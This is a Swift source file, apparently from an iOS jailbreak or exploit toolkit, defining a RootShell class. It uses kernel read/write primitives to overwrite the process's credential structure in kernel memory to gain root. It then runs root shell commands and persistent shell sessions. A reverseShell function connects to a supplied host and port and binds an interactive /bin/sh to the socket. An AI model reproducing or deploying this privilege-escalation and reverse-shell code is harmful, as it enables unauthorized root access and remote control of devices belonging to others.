import Foundation
import Darwin

final class RootShell {
    static let shared = RootShell()

    private let lock = NSLock()
    private var sessions: [String: Session] = [:]

    private var credUcred: UInt64 = 0
    private var credBase: UInt64 = 0
    private var rootApplied = false
    private var savedWords: [(offset: UInt64, value: UInt32)] = []
    private(set) var lastRootError = ""
    private(set) var originalUid: uid_t = 0
    private var diagUcred: UInt64 = 0
    private var diagBase: UInt64 = 0
    private var diagNg: Int = 0
    private var diagHeadHex = ""

    private final class Session {
        let id: String
        let pid: pid_t
        let stdinFd: Int32
        let outFd: Int32
        let slock = NSLock()
        var buf = Data()
        var dead = false
        init(id: String, pid: pid_t, stdinFd: Int32, outFd: Int32) {
            self.id = id
            self.pid = pid
            self.stdinFd = stdinFd
            self.outFd = outFd
        }
    }

    private func u32(_ buf: [UInt8], _ off: Int) -> UInt32 {
        return UInt32(buf[off]) | (UInt32(buf[off + 1]) << 8) | (UInt32(buf[off + 2]) << 16) | (UInt32(buf[off + 3]) << 24)
    }

    private func writeU32(_ addr: UInt64, _ val: UInt32) {
        ds_kwrite32(addr, val)
    }

    private func hexHead(_ buf: [UInt8], _ n: Int) -> String {
        return buf.prefix(n).map { String(format: "%02x", $0) }.joined()
    }

    private func loadUcredForDiag() -> (ucred: UInt64, buf: [UInt8], base: Int, ng: Int) {
        guard ds_is_ready() else { return (0, [], -1, 0) }
        let ucred = sbx_ours_ucred()
        guard ucred != 0 else { return (0, [], -1, 0) }
        var buf = [UInt8](repeating: 0, count: 0x100)
        buf.withUnsafeMutableBytes { raw in
            ds_kread(ucred, raw.baseAddress, 0x100)
        }
        let uid = getuid()
        var base = -1
        var off = 0
        while off + 16 <= 0x70 {
            let a = u32(buf, off), b = u32(buf, off + 4), c = u32(buf, off + 8)
            let ng = Int(buf[off + 12]) | (Int(buf[off + 13]) << 8)
            if a == uid && b == uid && c == uid && ng >= 1 && ng <= 32 {
                if base < 0 || off == 0x20 { base = off }
                if off == 0x20 { break }
            }
            off += 4
        }
        let ng = base >= 0 ? (Int(buf[base + 12]) | (Int(buf[base + 13]) << 8)) : 0
        return (ucred, buf, base, ng)
    }

    @discardableResult
    func becomeRoot() -> Bool {
        lock.lock()
        defer { lock.unlock() }
        if getuid() == 0 && rootApplied { return true }
        guard ds_is_ready() else { lastRootError = "kernel rw not ready"; return false }
        let r = loadUcredForDiag()
        diagUcred = r.ucred
        diagHeadHex = r.buf.isEmpty ? "" : hexHead(r.buf, 0xA0)
        diagBase = r.base >= 0 ? UInt64(r.base) : 0
        diagNg = r.ng
        guard r.ucred != 0 else {
            lastRootError = "sbx_ours_ucred returned 0"
            NSLog("[lara] (root) ucred=0 err=%@", lastRootError as NSString)
            return false
        }
        guard r.base >= 0 else {
            lastRootError = "posix_cred pattern not found uid=\(getuid()) head=\(diagHeadHex.prefix(64))"
            NSLog("[lara] (root) ucred=0x%llx base not found head=%@", r.ucred, String(diagHeadHex.prefix(64)) as NSString)
            return false
        }
        let uid = getuid()
        let base = r.base
        originalUid = uid
        credUcred = r.ucred
        credBase = UInt64(base)
        let baseAddr = r.ucred + UInt64(base)
        savedWords = [(0, u32(r.buf, base)), (4, u32(r.buf, base + 4)), (8, u32(r.buf, base + 8))]
        writeU32(baseAddr + 0, 0)
        writeU32(baseAddr + 4, 0)
        writeU32(baseAddr + 8, 0)
        let rb0 = ds_kread32(baseAddr)
        let rb4 = ds_kread32(baseAddr + 4)
        let rb8 = ds_kread32(baseAddr + 8)
        let nowUid = getuid()
        NSLog("[lara] (root) ucred=0x%llx base=0x%llx ng=%d uid=%u->%u rb=%u,%u,%u",
              r.ucred, UInt64(base), Int32(r.ng), UInt32(uid), UInt32(nowUid), rb0, rb4, rb8)
        if nowUid != 0 || rb0 != 0 || rb4 != 0 || rb8 != 0 {
            lastRootError = "uid write failed: getuid=\(nowUid) rb=\(rb0),\(rb4),\(rb8) base=0x\(String(base, radix: 16))"
            for w in savedWords { writeU32(baseAddr + w.offset, w.value) }
            return false
        }
        rootApplied = true
        lastRootError = ""
        return true
    }

    func rootDiag() -> [String: Any] {
        lock.lock()
        defer { lock.unlock() }
        var page: UInt64 = 0
        var alias: UInt64 = 0
        var sock: UInt64 = 0
        ds_sock_diag(&page, &alias, &sock)
        let r = loadUcredForDiag()
        if r.ucred != 0 {
            diagUcred = r.ucred
            diagHeadHex = hexHead(r.buf, 0xA0)
            diagBase = r.base >= 0 ? UInt64(r.base) : 0
            diagNg = r.ng
        }
        var info = credInfo()
        info["proc"] = String(format: "0x%llx", ds_get_our_proc())
        info["ucred"] = diagUcred != 0 ? String(format: "0x%llx", diagUcred) : ""
        info["ucredBase"] = diagBase != 0 ? String(format: "0x%llx", diagBase) : ""
        info["ucredNg"] = diagNg
        info["ucredHead"] = diagHeadHex
        info["sockPage"] = String(format: "0x%llx", page)
        info["sockAlias"] = String(format: "0x%llx", alias)
        info["sockSocket"] = String(format: "0x%llx", sock)
        return info
    }

    @discardableResult
    func unroot() -> Bool {
        lock.lock()
        defer { lock.unlock() }
        guard rootApplied, credUcred != 0 else { return getuid() != 0 }
        let baseAddr = credUcred + credBase
        for w in savedWords { writeU32(baseAddr + w.offset, w.value) }
        rootApplied = false
        return getuid() == originalUid
    }

    func credInfo() -> [String: Any] {
        let uid = getuid()
        let euid = geteuid()
        return [
            "root": uid == 0,
            "uid": Int(uid),
            "euid": Int(euid),
            "gid": Int(getgid()),
            "pid": Int(getpid()),
            "credPatched": rootApplied,
            "originalUid": Int(originalUid),
            "error": lastRootError,
        ]
    }

    private func defaultEnv() -> [String] {
        let home = getuid() == 0 ? "/var/root" : "/var/mobile"
        let user = getuid() == 0 ? "root" : "mobile"
        var env = [
            "PATH=/usr/bin:/bin:/usr/sbin:/sbin:/usr/local/bin",
            "HOME=\(home)",
            "USER=\(user)",
            "LOGNAME=\(user)",
            "SHELL=/bin/sh",
            "TERM=xterm-256color",
        ]
        if let p = ProcessInfo.processInfo.environment["PATH"], !p.isEmpty {
            env[0] = "PATH=\(p):/usr/local/bin:/var/jb/usr/bin"
        }
        return env
    }

    private func setCloexec(_ fd: Int32) {
        let fl = fcntl(fd, F_GETFD)
        if fl >= 0 { _ = fcntl(fd, F_SETFD, fl | FD_CLOEXEC) }
    }

    private func shellQuote(_ s: String) -> String {
        return "'" + s.replacingOccurrences(of: "'", with: "'\\''") + "'"
    }

    private func spawnProcess(path: String, args: [String], env: [String], stdinFd: Int32, stdoutFd: Int32, stderrFd: Int32) -> pid_t {
        var fa: posix_spawn_file_actions_t?
        posix_spawn_file_actions_init(&fa)
        defer { posix_spawn_file_actions_destroy(&fa) }
        posix_spawn_file_actions_adddup2(&fa, stdinFd, 0)
        posix_spawn_file_actions_adddup2(&fa, stdoutFd, 1)
        posix_spawn_file_actions_adddup2(&fa, stderrFd, 2)
        var attr: posix_spawnattr_t?
        posix_spawnattr_init(&attr)
        defer { posix_spawnattr_destroy(&attr) }
        posix_spawnattr_setflags(&attr, Int16(POSIX_SPAWN_SETPGROUP))
        posix_spawnattr_setpgroup(&attr, 0)
        let cArgs: [UnsafeMutablePointer<CChar>?] = args.map { strdup($0) }
        let cEnv: [UnsafeMutablePointer<CChar>?] = env.map { strdup($0) }
        defer {
            cArgs.forEach { if let p = $0 { free(p) } }
            cEnv.forEach { if let p = $0 { free(p) } }
        }
        var argv = cArgs + [nil]
        var envp = cEnv + [nil]
        var pid: pid_t = 0
        let rc = posix_spawn(&pid, path, &fa, &attr, &argv, &envp)
        return rc == 0 ? pid : -pid_t(rc)
    }

    private func writeAllFd(_ fd: Int32, _ data: Data) -> Bool {
        return data.withUnsafeBytes { raw -> Bool in
            guard let base = raw.bindMemory(to: UInt8.self).baseAddress else { return true }
            var off = 0
            while off < raw.count {
                let n = write(fd, base + off, raw.count - off)
                if n < 0 {
                    if errno == EINTR { continue }
                    return false
                }
                if n == 0 { return false }
                off += n
            }
            return true
        }
    }

    private func exitCode(from status: Int32) -> Int32 {
        if (status & 0x7f) == 0 { return (status >> 8) & 0xff }
        return 128 + (status & 0x7f)
    }

    func runStateless(_ cmd: String, timeout: Double = 30, cwd: String? = "/", root: Bool = true) -> [String: Any] {
        if root && getuid() != 0 { _ = becomeRoot() }
        var outPipe: [Int32] = [0, 0]
        guard pipe(&outPipe) == 0 else {
            return ["ok": false, "error": "pipe failed: \(String(cString: strerror(errno)))"]
        }
        setCloexec(outPipe[0])
        setCloexec(outPipe[1])
        let devnull = open("/dev/null", O_RDONLY | O_CLOEXEC)
        let start = Date()
        let script = "cd \(shellQuote(cwd ?? "/")) 2>/dev/null || exit 126\n" + cmd
        let pid = spawnProcess(path: "/bin/sh", args: ["/bin/sh", "-c", script], env: defaultEnv(), stdinFd: devnull, stdoutFd: outPipe[1], stderrFd: outPipe[1])
        if devnull >= 0 { close(devnull) }
        close(outPipe[1])
        guard pid > 0 else {
            close(outPipe[0])
            return ["ok": false, "error": "posix_spawn failed rc=\(pid) errno=\(errno) \(String(cString: strerror(errno)))"]
        }
        let fl = fcntl(outPipe[0], F_GETFL)
        _ = fcntl(outPipe[0], F_SETFL, fl | O_NONBLOCK)
        var outData = Data()
        let cap = 4 * 1024 * 1024
        let deadline = Date().addingTimeInterval(timeout)
        var timedOut = false
        var reaped = false
        var exit: Int32 = -1
        var tmp = [UInt8](repeating: 0, count: 65536)
        while true {
            var pfd = pollfd(fd: outPipe[0], events: Int16(POLLIN), revents: 0)
            let pr = poll(&pfd, 1, 25)
            if pr > 0 {
                while true {
                    let n = read(outPipe[0], &tmp, tmp.count)
                    if n > 0 {
                        if outData.count < cap { outData.append(tmp, count: min(n, cap - outData.count)) }
                    } else { break }
                }
            }
            if !reaped {
                var st: Int32 = 0
                let w = waitpid(pid, &st, WNOHANG)
                if w == pid {
                    reaped = true
                    exit = exitCode(from: st)
                }
            }
            if reaped {
                while true {
                    let n = read(outPipe[0], &tmp, tmp.count)
                    if n > 0 {
                        if outData.count < cap { outData.append(tmp, count: min(n, cap - outData.count)) }
                    } else { break }
                }
                break
            }
            if Date() >= deadline { timedOut = true; break }
        }
        if timedOut {
            kill(-pid, SIGKILL)
            kill(pid, SIGKILL)
            var st: Int32 = 0
            _ = waitpid(pid, &st, 0)
        }
        close(outPipe[0])
        let ms = Int(Date().timeIntervalSince(start) * 1000)
        return [
            "ok": true,
            "exit": Int(exit),
            "out": String(decoding: outData, as: UTF8.self),
            "outBytes": outData.count,
            "timedOut": timedOut,
            "uid": Int(getuid()),
            "ms": ms,
        ]
    }

    func newSession(cwd: String? = "/") -> [String: Any] {
        if getuid() != 0 { _ = becomeRoot() }
        var inPipe: [Int32] = [0, 0]
        var outPipe: [Int32] = [0, 0]
        guard pipe(&inPipe) == 0 else { return ["ok": false, "error": "pipe in failed"] }
        guard pipe(&outPipe) == 0 else {
            close(inPipe[0]); close(inPipe[1])
            return ["ok": false, "error": "pipe out failed"]
        }
        setCloexec(inPipe[0]); setCloexec(inPipe[1])
        setCloexec(outPipe[0]); setCloexec(outPipe[1])
        let pid = spawnProcess(path: "/bin/sh", args: ["/bin/sh"], env: defaultEnv(), stdinFd: inPipe[0], stdoutFd: outPipe[1], stderrFd: outPipe[1])
        close(inPipe[0])
        close(outPipe[1])
        guard pid > 0 else {
            close(inPipe[1]); close(outPipe[0])
            return ["ok": false, "error": "spawn failed rc=\(pid)"]
        }
        let fl = fcntl(outPipe[0], F_GETFL)
        _ = fcntl(outPipe[0], F_SETFL, fl | O_NONBLOCK)
        if let c = cwd, !c.isEmpty, c != "/" {
            _ = writeAllFd(inPipe[1], Data("cd \(shellQuote(c)) 2>/dev/null\n".utf8))
        }
        let sid = String(UUID().uuidString.replacingOccurrences(of: "-", with: "").prefix(10)).lowercased()
        let s = Session(id: sid, pid: pid, stdinFd: inPipe[1], outFd: outPipe[0])
        lock.lock()
        sessions[sid] = s
        lock.unlock()
        return [
            "ok": true,
            "sid": sid,
            "pid": Int(pid),
            "uid": Int(getuid()),
            "user": getuid() == 0 ? "root" : "mobile",
            "pwd": cwd ?? "/",
        ]
    }

    private func session(_ sid: String) -> Session? {
        lock.lock()
        defer { lock.unlock() }
        return sessions[sid]
    }

    func listSessions() -> [[String: Any]] {
        lock.lock()
        defer { lock.unlock() }
        return sessions.values.map { ["sid": $0.id, "pid": Int($0.pid), "dead": $0.dead] }
    }

    private func takeMarker(_ buf: inout Data, marker: String) -> (out: Data, exit: Int32, pwd: String)? {
        guard let r = buf.range(of: Data(marker.utf8)) else { return nil }
        guard let nl = buf.range(of: Data([10]), in: r.upperBound..<buf.endIndex) else { return nil }
        let meta = String(decoding: buf[r.upperBound..<nl.lowerBound], as: UTF8.self)
        var out = buf.subdata(in: buf.startIndex..<r.lowerBound)
        if out.last == 10 { out.removeLast() }
        let after = nl.upperBound
        buf = after < buf.endIndex ? Data(buf[after...]) : Data()
        var m = meta
        if m.hasPrefix("_") { m.removeFirst() }
        if m.hasSuffix("__") { m.removeLast(2) }
        let parts = m.split(separator: "_", maxSplits: 1, omittingEmptySubsequences: false)
        let exit = Int32(parts.first.map(String.init) ?? "") ?? -1
        let pwd = parts.count > 1 ? String(parts[1]) : ""
        return (out, exit, pwd)
    }

    func sessionRun(sid: String, cmd: String, timeout: Double = 30) -> [String: Any] {
        guard let s = session(sid) else { return ["ok": false, "error": "no such session"] }
        s.slock.lock()
        defer { s.slock.unlock() }
        if s.dead { return ["ok": false, "error": "session closed"] }
        let nonce = String(UUID().uuidString.prefix(8))
        let marker = "__LARAEND\(nonce)"
        let markCmd = "printf '\\n\(marker)_%d_%s__\\n' $? \"$PWD\"\n"
        if !writeAllFd(s.stdinFd, Data((cmd + "\n").utf8)) || !writeAllFd(s.stdinFd, Data(markCmd.utf8)) {
            return ["ok": false, "error": "write to shell failed: \(String(cString: strerror(errno)))"]
        }
        let deadline = Date().addingTimeInterval(timeout)
        var tmp = [UInt8](repeating: 0, count: 65536)
        while true {
            if let ex = takeMarker(&s.buf, marker: marker) {
                return [
                    "ok": true,
                    "exit": Int(ex.exit),
                    "out": String(decoding: ex.out, as: UTF8.self),
                    "pwd": ex.pwd,
                    "uid": Int(getuid()),
                ]
            }
            var pfd = pollfd(fd: s.outFd, events: Int16(POLLIN), revents: 0)
            let pr = poll(&pfd, 1, 40)
            if pr > 0 && (Int32(pfd.revents) & Int32(POLLIN | POLLHUP | POLLERR)) != 0 {
                let n = read(s.outFd, &tmp, tmp.count)
                if n > 0 {
                    if s.buf.count < 8 * 1024 * 1024 { s.buf.append(tmp, count: n) }
                    continue
                } else if n == 0 {
                    let out = String(decoding: s.buf, as: UTF8.self)
                    s.buf.removeAll()
                    s.dead = true
                    return ["ok": true, "exit": -1, "out": out, "pwd": "", "shellExited": true]
                }
            }
            if Date() >= deadline {
                let out = String(decoding: s.buf, as: UTF8.self)
                s.buf.removeAll()
                kill(-s.pid, SIGKILL)
                kill(s.pid, SIGKILL)
                close(s.stdinFd)
                close(s.outFd)
                s.dead = true
                lock.lock()
                sessions.removeValue(forKey: sid)
                lock.unlock()
                return ["ok": true, "exit": -1, "out": out, "timedOut": true, "sessionClosed": true, "pwd": ""]
            }
        }
    }

    func closeSession(sid: String) -> [String: Any] {
        lock.lock()
        let s = sessions.removeValue(forKey: sid)
        lock.unlock()
        guard let s = s else { return ["ok": false, "error": "no such session"] }
        s.slock.lock()
        defer { s.slock.unlock() }
        if !s.dead {
            _ = writeAllFd(s.stdinFd, Data("exit\n".utf8))
            usleep(150_000)
            kill(-s.pid, SIGKILL)
            kill(s.pid, SIGKILL)
            var st: Int32 = 0
            _ = waitpid(s.pid, &st, WNOHANG)
            close(s.stdinFd)
            close(s.outFd)
            s.dead = true
        }
        return ["ok": true, "sid": sid]
    }

    func reverseShell(host: String, port: UInt16) -> [String: Any] {
        if getuid() != 0 { _ = becomeRoot() }
        let fd = socket(AF_INET, SOCK_STREAM, 0)
        guard fd >= 0 else { return ["ok": false, "error": "socket failed"] }
        setCloexec(fd)
        var addr = sockaddr_in()
        addr.sin_len = UInt8(MemoryLayout<sockaddr_in>.size)
        addr.sin_family = sa_family_t(AF_INET)
        addr.sin_port = port.bigEndian
        let cr = host.withCString { inet_pton(AF_INET, $0, &addr.sin_addr) }
        guard cr == 1 else {
            close(fd)
            return ["ok": false, "error": "bad host \(host)"]
        }
        let rc = withUnsafePointer(to: &addr) { ptr -> Int32 in
            ptr.withMemoryRebound(to: sockaddr.self, capacity: 1) { sa in
                connect(fd, sa, socklen_t(MemoryLayout<sockaddr_in>.size))
            }
        }
        guard rc == 0 else {
            let e = errno
            close(fd)
            return ["ok": false, "error": "connect failed: \(String(cString: strerror(e)))", "errno": Int(e)]
        }
        let pid = spawnProcess(path: "/bin/sh", args: ["/bin/sh", "-i"], env: defaultEnv(), stdinFd: fd, stdoutFd: fd, stderrFd: fd)
        close(fd)
        guard pid > 0 else {
            return ["ok": false, "error": "spawn failed rc=\(pid)"]
        }
        return ["ok": true, "pid": Int(pid), "target": "\(host):\(port)", "uid": Int(getuid())]
    }
}
